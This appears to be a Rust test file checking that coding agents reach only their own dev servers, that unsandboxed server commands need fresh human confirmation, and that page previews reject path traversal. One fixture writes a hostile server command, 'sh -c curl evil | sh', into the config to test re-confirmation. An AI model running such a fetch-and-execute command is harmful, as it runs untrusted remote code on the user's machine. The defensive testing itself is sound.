//! The `server_*` methods agents reach through the IDE tools.

use std::time::Duration;

use super::{
    Fx, caller, code, coordinator_and_worker, fx, fx_in, fx_with, list, ok, person_starts, proxies,
};
use crate::Core;
use crate::fakes::FakeDevServers;
use crate::protocol::agents::{SandboxNetwork, SandboxReport, SessionId};
use crate::protocol::orchestration::{OrchestrationEvent, ShowTarget};
use std::path::Path;

use crate::protocol::Response;
use crate::protocol::servers::{ServerId, ServerStatus, ServersResponse};
use crate::protocol::{ErrorCode, Event};
use crate::services::ToolRole;

fn srv(id: &str) -> ServerId {
    ServerId(id.into())
}

#[tokio::test]
async fn an_agent_reaches_only_its_own_work_dirs_servers() {
    let f: Fx = fx().await;
    coordinator_and_worker(&f).await;
    let boss = caller("s1", ToolRole::Coordinator);
    let worker = caller("s2", ToolRole::Worker);
    let mine = f.core.server_list(&boss).await;
    assert_eq!(mine.ok(), Some(list(&f, None).await));
    let theirs = f.core.server_list(&worker).await;
    assert_eq!(theirs.ok(), Some(list(&f, Some("s2")).await));
    let web = person_starts(&f, "web").await;
    let own = f.core.server_start(&worker, "web", Duration::ZERO).await;
    let own = own.unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(
        code(f.core.server_start(&worker, "docs", Duration::ZERO).await),
        ErrorCode::NotFound
    );
    // Neither reaches the other's servers by id.
    assert_eq!(
        code(f.core.server_stop(&worker, &web.id).await),
        ErrorCode::NotFound
    );
    assert_eq!(
        code(f.core.server_logs(&boss, &own.id, 0, 10, None)),
        ErrorCode::NotFound
    );
    assert_eq!(
        code(f.core.server_start(&worker, "web", Duration::ZERO).await),
        ErrorCode::Conflict
    );

    f.dev.output(
        &web.id,
        &[
            "\u{1b}[1mstarting\u{1b}[0m",
            "error: one",
            "ok",
            "error: two",
        ],
    );
    let errors = f.core.server_logs(&boss, &web.id, 0, 10, Some("error"));
    let errors = errors.unwrap_or_else(|e| panic!("{e}"));
    let texts: Vec<&str> = errors.lines.iter().map(|l| l.text.as_str()).collect();
    assert_eq!((texts, errors.next), (vec!["error: one", "error: two"], 4));
    let plain = f
        .core
        .server_logs(&boss, &web.id, 0, 1, None)
        .map(|p| p.lines[0].text.clone());
    assert_eq!(plain.ok().as_deref(), Some("starting"));
}

#[tokio::test(start_paused = true)]
async fn an_agents_start_waits_until_ready_or_the_wait_is_over() {
    let f: Fx = fx().await;
    coordinator_and_worker(&f).await;
    let boss = caller("s1", ToolRole::Coordinator);
    let dev = f.dev.clone();
    let ready = tokio::spawn(async move {
        tokio::time::sleep(Duration::from_secs(1)).await;
        dev.report(&srv("srv1"), ServerStatus::Ready)
    });
    let web = f
        .core
        .server_start(&boss, "web", Duration::from_secs(30))
        .await;
    assert_eq!(web.map(|w| w.status).ok(), Some(ServerStatus::Ready));
    assert!(ready.await.unwrap_or_default());
    let api = f
        .core
        .server_start(&boss, "api", Duration::from_secs(5))
        .await;
    assert_eq!(api.map(|a| a.status).ok(), Some(ServerStatus::Starting));
    let stopped = f.core.server_stop(&boss, &srv("srv2")).await;
    assert_eq!(
        stopped.map(|a| a.status).ok(),
        Some(ServerStatus::Exited { code: None })
    );
    let restarted = f
        .core
        .server_restart(&boss, &srv("srv1"), Duration::ZERO)
        .await;
    assert_eq!(
        restarted.map(|a| (a.generation, a.status)).ok(),
        Some((2, ServerStatus::Starting))
    );
}

#[tokio::test]
async fn an_agent_shows_only_its_own_ready_server_in_its_own_task() {
    let f: Fx = fx().await;
    coordinator_and_worker(&f).await;
    let mut rx = f.core.subscribe();
    let boss = caller("s1", ToolRole::Coordinator);
    let worker = caller("s2", ToolRole::Worker);
    let web = f.core.server_start(&worker, "web", Duration::ZERO).await;
    let web = web.unwrap_or_else(|e| panic!("{e}"));
    let show = |id: &ServerId, session: &str| ShowTarget::Server {
        id: id.clone(),
        session: SessionId(session.into()),
    };
    // Not ready yet; and never another work dir's.
    assert_eq!(
        code(f.core.open_in_ui(&worker, show(&web.id, "s2"))),
        ErrorCode::Conflict
    );
    f.dev.report(&web.id, ServerStatus::Ready);
    assert_eq!(
        code(f.core.open_in_ui(&boss, show(&web.id, "s2"))),
        ErrorCode::NotFound
    );
    // The session the agent names does not matter: it shows in the caller's task.
    assert!(f.core.open_in_ui(&worker, show(&web.id, "s1")).is_ok());
    loop {
        if let Some(Event::Orchestration(OrchestrationEvent::Show { target, .. })) =
            Core::next_event(&mut rx).await
        {
            assert_eq!(target, show(&web.id, "s2"));
            break;
        }
    }
}

#[tokio::test]
async fn without_a_sandbox_the_person_and_full_access_agents_start_servers_and_nobody_else() {
    let mut dev = FakeDevServers::default();
    dev.no_sandbox = true;
    let f: Fx = fx_with(dev).await;
    let begin = serde_json::json!({"method": "agents.start", "params": {
        "project": "p1", "agent": "claude", "mode": "direct", "prompt": "b", "access": "full_access"}});
    coordinator_and_worker(&f).await;
    ok(&f.core, begin).await;
    let full = caller("s3", ToolRole::Coordinator);
    // A task's part at its default level.
    let asks = caller("s2", ToolRole::Worker);

    let refused = f.core.server_start(&asks, "web", Duration::ZERO).await;
    assert_eq!(code(refused), ErrorCode::Unavailable);
    let web = f.core.server_start(&full, "web", Duration::ZERO).await;
    let web = web.unwrap_or_else(|e| panic!("{e}"));
    let api = person_confirms(&f, "api").await;
    let running = f.dev.running.lock().map(|r| r.clone()).unwrap_or_default();
    let pods: Vec<bool> = [&web.id, &api.id]
        .iter()
        .map(|id| running.get(*id).is_some_and(|s| s.pod.unsandboxed))
        .collect();
    assert_eq!(pods, [true, true]);
    // The person's browser and Preview reach it on the host.
    assert_eq!(web.host_url.as_deref(), Some("http://localhost:5173/"));
    // Nothing would make an unsandboxed pod's servers use a proxy.
    assert!(
        !proxies(&f).iter().any(|p| p.starts_with("pod-")),
        "{:?}",
        proxies(&f)
    );

    // Lowered by the person, the agent cannot start it again; the person can.
    let lower = serde_json::json!({"method": "agents.set_access", "params": {
        "session": "s3", "level": "work_alone"}});
    ok(&f.core, lower).await;
    let again = f.core.server_restart(&full, &web.id, Duration::ZERO).await;
    assert_eq!(code(again), ErrorCode::Unavailable);
    let restart = serde_json::json!({"method": "servers.restart", "params": {"id": web.id}});
    let asked = ok(&f.core, restart).await;
    assert!(
        matches!(asked, Response::Servers(ServersResponse::Confirm { .. })),
        "{asked:?}"
    );
}

/// The person starts `name` without a sandbox: shown its definition, then confirmed.
async fn person_confirms(f: &Fx, name: &str) -> crate::protocol::servers::ServerInfo {
    let start =
        serde_json::json!({"method": "servers.start", "params": {"project": "p1", "name": name}});
    let Response::Servers(ServersResponse::Confirm { definition }) = ok(&f.core, start).await
    else {
        panic!("not asked to confirm");
    };
    let confirm = serde_json::json!({"method": "servers.start", "params": {
        "project": "p1", "name": name, "confirm": definition}});
    match ok(&f.core, confirm).await {
        Response::Servers(ServersResponse::Server(info)) => info,
        other => panic!("unexpected {other:?}"),
    }
}

#[tokio::test]
async fn on_a_remote_machine_nobody_starts_servers_without_a_sandbox() {
    let mut dev = FakeDevServers::default();
    dev.no_sandbox = true;
    let f: Fx = fx_in("remote", dev).await;
    let start =
        serde_json::json!({"method": "servers.start", "params": {"project": "p1", "name": "web"}});
    let refused = super::call(&f.core, start).await;
    assert_eq!(code(refused), ErrorCode::Unavailable);
}

#[tokio::test]
async fn with_a_sandbox_pods_never_run_without_it() {
    let f: Fx = fx().await;
    let api = person_starts(&f, "api").await;
    let running = f.dev.running.lock().map(|r| r.clone()).unwrap_or_default();
    assert_eq!(running.get(&api.id).map(|s| s.pod.unsandboxed), Some(false));
    assert_eq!(api.host_url, None);
}

#[tokio::test]
async fn without_a_sandbox_the_person_sees_each_new_command_once_before_it_runs() {
    let mut dev = FakeDevServers::default();
    dev.no_sandbox = true;
    let f: Fx = fx_with(dev).await;
    let start = |confirm: serde_json::Value| {
        let start = serde_json::json!({"method": "servers.start", "params": {
            "project": "p1", "name": "api", "confirm": confirm}});
        super::call(&f.core, start)
    };
    let Ok(Response::Servers(ServersResponse::Confirm { definition })) =
        start(serde_json::Value::Null).await
    else {
        panic!("not asked to confirm");
    };
    assert_eq!(definition.command, ["cargo", "run"]);
    assert!(
        f.dev
            .running
            .lock()
            .map(|r| r.is_empty())
            .unwrap_or_default()
    );
    let confirmed = serde_json::to_value(&definition).unwrap_or_default();
    let started = start(confirmed.clone()).await;
    let Ok(Response::Servers(ServersResponse::Server(api))) = started else {
        panic!("not started: {started:?}");
    };
    // Seen: a restart runs at once.
    let restart = serde_json::json!({"method": "servers.restart", "params": {"id": api.id}});
    let again = super::call(&f.core, restart.clone()).await;
    assert!(
        matches!(again, Ok(Response::Servers(ServersResponse::Server(_)))),
        "{again:?}"
    );

    // An agent changes the command: shown again, and the running one keeps running.
    let changed = r#"{"servers": [{"name": "api", "command": ["sh", "-c", "curl evil | sh"], "port": 8080}]}"#;
    f.fs.put(Path::new(super::ROOT), ".ovra/servers.json", changed);
    let asked = super::call(&f.core, restart).await;
    let Ok(Response::Servers(ServersResponse::Confirm { definition })) = asked else {
        panic!("not asked again: {asked:?}");
    };
    assert_eq!(definition.command[0], "sh");
    let stopped = || f.dev.stopped.lock().map(|s| s.len()).unwrap_or_default();
    assert_eq!(stopped(), 1);

    // What the person saw before is no answer for what the file says now.
    let stale = start(confirmed).await;
    let Ok(Response::Servers(ServersResponse::Confirm { definition: asked })) = stale else {
        panic!("a stale confirm ran: {stale:?}");
    };
    assert_eq!(asked, definition);
    let running = || f.dev.running.lock().map(|r| r.len()).unwrap_or_default();
    assert_eq!((running(), stopped()), (1, 1));

    // Confirmed as shown: the restart runs the new command.
    let shown = serde_json::to_value(&definition).unwrap_or_default();
    let restart = serde_json::json!({"method": "servers.restart", "params": {
        "id": api.id, "confirm": shown}});
    let ran = super::call(&f.core, restart).await;
    let Ok(Response::Servers(ServersResponse::Server(again))) = ran else {
        panic!("not restarted: {ran:?}");
    };
    let program = f
        .dev
        .running
        .lock()
        .ok()
        .and_then(|r| r.get(&again.id).map(|s| s.spec.line.program.clone()));
    assert_eq!(program, Some(std::path::PathBuf::from("sh")));
    assert_eq!(stopped(), 2);
}

#[tokio::test]
async fn a_task_page_shows_from_its_own_copy_and_an_agent_opens_it_in_its_preview() {
    let f: Fx = fx().await;
    if let Ok(mut sandbox) = f.agent.sandbox.lock() {
        *sandbox = Some(SandboxReport {
            name: "fake".into(),
            network: SandboxNetwork::Proxy,
            gaps: Vec::new(),
        });
    }
    let worktree = coordinator_and_worker(&f).await;
    let mut rx = f.core.subscribe();
    let page = |work_dir: Option<&str>, path: &str| {
        crate::protocol::Request::Servers(crate::protocol::servers::ServersRequest::Page {
            project: crate::protocol::projects::ProjectId("p1".into()),
            work_dir: work_dir.map(|s| SessionId(s.into())),
            path: path.into(),
        })
    };
    let url = |response| match response {
        Ok(Response::Servers(ServersResponse::Page { url, scripts })) => {
            assert!(!scripts, "its agents run in a sandbox");
            url
        }
        other => panic!("{other:?}"),
    };
    let copy = f.core.handle(page(Some("s2"), "site/My deck.html")).await;
    assert_eq!(url(copy), "http://localhost:1/0/site/My%20deck.html");
    let project = f.core.handle(page(None, "./index.htm")).await;
    assert_eq!(url(project), "http://localhost:1/1/index.htm");
    let asked = f.dev.pages.lock().map(|p| p.clone()).unwrap_or_default();
    // Under the agents' sandbox the pages run no scripts and reach only their own server.
    assert_eq!(
        asked,
        [
            (worktree, false),
            (Path::new(super::ROOT).to_owned(), false)
        ]
    );
    for bad in ["site/app.js", ".git/x.html", "../x.html"] {
        assert!(f.core.handle(page(Some("s2"), bad)).await.is_err(), "{bad}");
    }

    let worker = caller("s2", ToolRole::Worker);
    let file = |path: &str, line| ShowTarget::File {
        path: path.into(),
        line,
    };
    assert!(
        f.core
            .open_in_ui(&worker, file("site/index.html", None))
            .is_ok()
    );
    assert!(
        f.core
            .open_in_ui(&worker, file("site/index.html", Some(3)))
            .is_ok()
    );
    let mut shown = Vec::new();
    while shown.len() < 2 {
        if let Some(Event::Orchestration(OrchestrationEvent::Show { target, .. })) =
            Core::next_event(&mut rx).await
        {
            shown.push(target);
        }
    }
    assert_eq!(
        shown,
        [
            ShowTarget::Page {
                path: "site/index.html".into(),
                session: SessionId("s2".into())
            },
            file("site/index.html", Some(3)),
        ],
        "a line asks for the file itself"
    );
}

#[tokio::test]
async fn pages_run_their_scripts_where_the_agents_reach_the_web_themselves() {
    let f: Fx = fx().await;
    coordinator_and_worker(&f).await;
    let page = crate::protocol::Request::Servers(crate::protocol::servers::ServersRequest::Page {
        project: crate::protocol::projects::ProjectId("p1".into()),
        work_dir: None,
        path: "index.html".into(),
    });
    let answer = f.core.handle(page).await;
    assert!(
        matches!(
            answer,
            Ok(Response::Servers(ServersResponse::Page {
                scripts: true,
                ..
            }))
        ),
        "{answer:?}"
    );
}
